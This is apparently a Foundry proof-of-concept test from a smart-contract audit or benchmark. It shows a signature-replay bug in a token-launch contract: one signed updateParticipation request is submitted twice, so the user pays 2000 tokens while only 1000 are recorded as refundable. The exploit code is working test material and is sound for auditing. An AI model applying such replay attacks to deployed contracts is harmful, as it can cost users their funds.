// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";
import "../../src/Launch.sol";

contract Exploit_212_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _victim(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupLaunchGroup();
        _runReplay();
    }

    function _runReplay() private {
        bytes32 prevId = keccak256("prev");
        bytes32 newId = keccak256("new");
        uint256 initialAmount = 500 * 10 ** launch.tokenDecimals();
        uint256 newAmount = 1000 * 10 ** launch.tokenDecimals();

        ParticipationRequest memory pReq = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: prevId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: initialAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory pSig = _signRequest(abi.encode(pReq));

        vm.startPrank(user1);
        currency.approve(address(launch), 2000 * 10 ** launch.tokenDecimals());
        launch.participate(pReq, pSig);
        vm.stopPrank();

        UpdateParticipationRequest memory uReq = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: newAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory uSig = _signRequest(abi.encode(uReq));

        vm.startPrank(user1);
        launch.updateParticipation(uReq, uSig);
        launch.updateParticipation(uReq, uSig);
        vm.stopPrank();

        ParticipationInfo memory info = launch.getParticipationInfo(newId);
        assertEq(info.currencyAmount, newAmount, "recorded refundable amount");
        assertEq(currency.balanceOf(user1), 0, "user paid 2000 but only 1000 recorded");
    }
}

